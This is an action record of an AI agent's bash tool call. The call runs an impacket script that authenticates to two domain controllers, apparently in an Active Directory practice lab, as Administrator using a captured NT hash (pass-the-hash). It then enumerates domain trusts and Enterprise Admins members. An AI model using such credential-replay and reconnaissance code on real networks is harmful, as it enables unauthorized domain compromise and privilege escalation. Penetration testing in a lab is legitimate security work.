# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cd /tmp \u0026\u0026 timeout 120 python3 - \u003c\u003c'PY'\nfrom impacket.ldap import ldap as il\ndef conv(a):\n    out={}\n    for it in a:\n        try: out[str(it[\"type\"])]=[str(x) for x in it[\"vals\"]] if it[\"vals\"] is not None else []\n        except Exception: pass\n    return out\nfor ip,base,label in [(\"192.168.56.11\",\"dc=north,dc=sevenkingdoms,dc=local\",\"north\"),(\"192.168.56.10\",\"dc=sevenkingdoms,dc=local\",\"root\")]:\n    print(\"=====\", label, ip, flush=True)\n    try:\n        c=il.LDAPConnection(\"ldap://%s:389\"%ip, base, ip)\n        c.login(\"Administrator\",\"\",\"NORTH\",\"\",\"dbd13e1c4e338284ac4e9874f7de6ef4\")\n        r=c.search(searchBase=\"cn=System,%s\"%base, scope=2, searchFilter=\"(objectClass=trustedDomain)\", attributes=[\"cn\",\"trustDirection\",\"trustType\",\"trustPartner\"], sizeLimit=0)\n        n=0\n        for it in r:\n            print(\"  TRUST:\", conv(it[\"attributes\"]), flush=True); n+=1\n        print(\"  trusts=\", n, flush=True)\n        r2=c.search(searchBase=base, scope=2, searchFilter=\"(\u0026(objectClass=group)(cn=Enterprise Admins))\", attributes=[\"cn\",\"member\"], sizeLimit=0)\n        for it in r2:\n            d=conv(it[\"attributes\"]); print(\"  EA members=%d\" % len(d.get(\"member\",[])), d.get(\"member\"), flush=True)\n        c.close()\n    except Exception as e:\n        print(\"  ERR\", type(e).__name__, repr(e)[:160], flush=True)\nPY","timeout":180},"identifier":"trust_eval_fixed"}
```

